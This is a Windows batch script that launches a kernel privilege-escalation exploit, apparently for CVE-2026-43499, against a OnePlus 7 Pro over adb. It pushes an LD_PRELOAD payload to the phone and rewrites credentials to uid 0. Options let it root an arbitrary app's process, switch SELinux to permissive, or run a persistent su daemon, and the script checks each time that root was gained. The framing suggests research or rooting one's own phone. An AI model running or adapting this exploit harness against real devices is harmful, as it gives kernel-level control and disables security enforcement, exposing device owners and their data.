@echo off
rem Temporary root on OnePlus 7 Pro (GM1910, 4.14.190-perf+ / SM8150)
rem via CVE-2026-43499 (PI-futex proxy-lock rollback) + sigreturn vregs
rem overlay + parked select() fops table, then a cred rewrite.
rem
rem   run-root.bat                    root the injected helper (self)
rem   run-root.bat -r <package>       launch an app and root its process
rem   run-root.bat -d                 start the userspace su daemon
rem   run-root.bat -s <serial>        choose a device
rem   run-root.bat -k                 keep the pushed payload
rem   run-root.bat -h                 help
rem
rem Self mode keeps SELinux Enforcing. App mode (-r) also sets permissive
rem because the app's domain cannot otherwise reach protected paths; a
rem reboot restores everything. Apps lose root when their process restarts.
setlocal EnableExtensions EnableDelayedExpansion
set "ROOT=%~dp0"
set "DEV_TMP=/data/local/tmp"
set "PAYLOAD_NAME=lspriv-root.so"
set "BIN=%ROOT%research\cve-2026-43499\attempt\exploit\preload.so"
set "SU_BIN=%ROOT%research\cve-2026-43499\attempt\exploit\su"
set "SERIAL="
set "KEEP=0"
set "ROOT_APP="
set "DAEMON=0"

:parse
if "%~1"=="" goto ready
if /i "%~1"=="-s" goto arg_serial
if /i "%~1"=="--serial" goto arg_serial
if /i "%~1"=="-r" goto arg_app
if /i "%~1"=="--root-app" goto arg_app
if /i "%~1"=="-d" (set "DAEMON=1" & shift & goto parse)
if /i "%~1"=="--daemon" (set "DAEMON=1" & shift & goto parse)
if /i "%~1"=="-k" (set "KEEP=1" & shift & goto parse)
if /i "%~1"=="--keep" (set "KEEP=1" & shift & goto parse)
if /i "%~1"=="-h" goto usage
if /i "%~1"=="--help" goto usage
echo unknown option: %~1
exit /b 2

:arg_serial
if "%~2"=="" (
    echo -s needs a value
    exit /b 2
)
set "SERIAL=%~2"
shift
shift
goto parse

:arg_app
if "%~2"=="" (
    echo -r needs a package name
    exit /b 2
)
set "ROOT_APP=%~2"
shift
shift
goto parse

:ready
where adb >nul 2>&1
if errorlevel 1 (
    echo FAILED: adb not found in PATH
    exit /b 1
)
if not exist "%BIN%" (
    echo FAILED: payload missing: %BIN%
    echo build it first:
    echo   make -C research\cve-2026-43499\attempt\exploit NDK=%%NDK%%
    exit /b 1
)

if not "%SERIAL%"=="" goto have_serial
set "COUNT=0"
for /f "skip=1 tokens=2" %%d in ('adb devices') do if "%%d"=="device" set /a COUNT+=1
if not "%COUNT%"=="1" (
    echo FAILED: expected exactly one device, found %COUNT% ^(use -s ^<serial^>^)
    exit /b 1
)
set "ADB=adb"
goto after_serial

:have_serial
set "ADB=adb -s %SERIAL%"

:after_serial
call :shell_line BOOT "getprop sys.boot_completed"
if not "%BOOT%"=="1" (
    echo FAILED: device not booted ^(sys.boot_completed=%BOOT%^)
    exit /b 1
)

echo ==^> device
%ADB% shell id
echo ==^> push payload
%ADB% push "%BIN%" "%DEV_TMP%/%PAYLOAD_NAME%" >nul
if errorlevel 1 (
    echo FAILED: push failed
    exit /b 1
)

if "%DAEMON%"=="1" goto run_daemon
if not "%ROOT_APP%"=="" goto run_app

echo ==^> run exploit ^(about a minute; temporary root^)
%ADB% shell "cd %DEV_TMP% && LD_PRELOAD=./%PAYLOAD_NAME% id" > "%TEMP%\lspriv_out.txt" 2>&1
type "%TEMP%\lspriv_out.txt"

findstr /c:"uid=0 euid=0" "%TEMP%\lspriv_out.txt" >nul
if errorlevel 1 (
    echo FAILED: cred rewrite not confirmed
    goto cleanup_fail
)
findstr /c:"uid=0(root)" "%TEMP%\lspriv_out.txt" >nul
if errorlevel 1 (
    echo FAILED: id output is not root
    goto cleanup_fail
)
goto verify

:run_daemon
if not exist "%SU_BIN%" (
    echo FAILED: su binary missing: %SU_BIN%
    echo build it first:
    echo   make -C research\cve-2026-43499\attempt\exploit NDK=%%NDK%%
    exit /b 1
)
%ADB% push "%SU_BIN%" "%DEV_TMP%/su" >nul
if errorlevel 1 (
    echo FAILED: push su failed
    exit /b 1
)
%ADB% shell "chmod 755 %DEV_TMP%/su" >nul 2>&1
echo ==^> start userspace su daemon ^(the exploit roots the daemon process^)
set "SOCK=%DEV_TMP%/temp_su_%RANDOM%%RANDOM%.sock"
%ADB% shell "cd %DEV_TMP%; rm -f temp_su.sock su_daemon.log 2>/dev/null; LSPRIV_SU_SOCK=%SOCK% LSPRIV_PERMISSIVE=1 LD_PRELOAD=./%PAYLOAD_NAME% setsid ./su --daemon >./su_daemon.log 2>&1 < /dev/null &"
set /a WAIT=0
:wait_daemon
%ADB% shell "cd %DEV_TMP% && LSPRIV_SU_SOCK=%SOCK% ./su -c id" 2>nul | findstr /c:"uid=0(root)" >nul
if not errorlevel 1 goto daemon_ready
set /a WAIT+=1
if %WAIT% GEQ 45 (
    echo FAILED: su daemon did not answer
    %ADB% shell "tail -5 %DEV_TMP%/su_daemon.log"
    exit /b 1
)
ping -n 5 127.0.0.1 >nul
goto wait_daemon
:daemon_ready
echo   daemon answers as root
echo ==^> verify
%ADB% shell "cd %DEV_TMP% && LSPRIV_SU_SOCK=%SOCK% ./su -c id"
%ADB% shell "p=$(pidof su | cut -d' ' -f1); echo daemon pid=$p sid=$(cat /proc/$p/attr/current 2>/dev/null)"
%ADB% shell getenforce
echo OK: userspace su ready: %DEV_TMP%/su -c "id" ^(socket %SOCK%^)
exit /b 0

:run_app
echo ==^> launch %ROOT_APP%
%ADB% shell pm enable %ROOT_APP% >nul 2>&1
set "COMP="
for /f "delims=" %%a in ('%ADB% shell cmd package resolve-activity --brief -a android.intent.action.MAIN -c android.intent.category.LAUNCHER -p %ROOT_APP% 2^>nul') do set "COMP=%%a"
if "%COMP%"=="" (
    echo FAILED: no launcher activity for %ROOT_APP%
    goto cleanup_fail
)
%ADB% shell am start -n %COMP% >nul 2>&1
ping -n 4 127.0.0.1 >nul
set "TPID="
call :shell_line TPID "pidof %ROOT_APP%"
if "%TPID%"=="" (
    echo FAILED: %ROOT_APP% is not running
    goto cleanup_fail
)
echo   pid=%TPID%

echo ==^> root that process ^(permissive while testing^)
%ADB% shell "cd %DEV_TMP% && LSPRIV_TARGET_PID=%TPID% LSPRIV_PERMISSIVE=1 LD_PRELOAD=./%PAYLOAD_NAME% id" > "%TEMP%\lspriv_out.txt" 2>&1
type "%TEMP%\lspriv_out.txt"
findstr /c:"ok=1" "%TEMP%\lspriv_out.txt" >nul
if errorlevel 1 (
    echo FAILED: target cred rewrite not confirmed
    goto cleanup_fail
)
%ADB% shell ps -o PID,USER,NAME -p %TPID% > "%TEMP%\lspriv_ps.txt" 2>&1
type "%TEMP%\lspriv_ps.txt"
findstr /r /c:" root " "%TEMP%\lspriv_ps.txt" >nul
if errorlevel 1 (
    echo FAILED: target process is not root
    del "%TEMP%\lspriv_ps.txt" >nul 2>&1
    goto cleanup_fail
)
del "%TEMP%\lspriv_ps.txt" >nul 2>&1
echo OK: %ROOT_APP% pid %TPID% runs as uid 0; SELinux permissive until reboot
goto cleanup

:verify
echo ==^> verify
set "ENF="
call :shell_line ENF "getenforce"
if "%ENF%"=="" (
    ping -n 2 127.0.0.1 >nul
    call :shell_line ENF "getenforce"
)
if "%ENF%"=="" set "ENF=unknown"
echo   selinux: %ENF%

:cleanup
echo ==^> cleanup
if "%KEEP%"=="0" %ADB% shell "rm -f %DEV_TMP%/%PAYLOAD_NAME% %DEV_TMP%/log_*.txt" >nul 2>&1
del "%TEMP%\lspriv_out.txt" >nul 2>&1
exit /b 0

:cleanup_fail
if "%KEEP%"=="0" %ADB% shell "rm -f %DEV_TMP%/%PAYLOAD_NAME% %DEV_TMP%/log_*.txt" >nul 2>&1
del "%TEMP%\lspriv_out.txt" >nul 2>&1
exit /b 1

:shell_line
rem %1 = variable name, %2 = command; reads the first output line into %1
set "%~1="
%ADB% shell %~2 > "%TEMP%\lspriv_line.txt" 2>nul
if exist "%TEMP%\lspriv_line.txt" set /p "%~1="<"%TEMP%\lspriv_line.txt"
del "%TEMP%\lspriv_line.txt" >nul 2>&1
exit /b 0

:usage
echo Usage: run-root.bat [options]
echo.
echo   -r, --root-app ^<pkg^>  launch the app and root its process (permissive)
echo   -d, --daemon          start the userspace su daemon
echo   -s, --serial ^<SN^>     adb serial (needed when several devices are attached)
echo   -k, --keep            keep the pushed payload on the device
echo   -h, --help            this help
echo.
echo Self mode keeps Enforcing. App mode sets permissive so the app's domain
echo can reach protected paths; a reboot restores everything.
exit /b 0
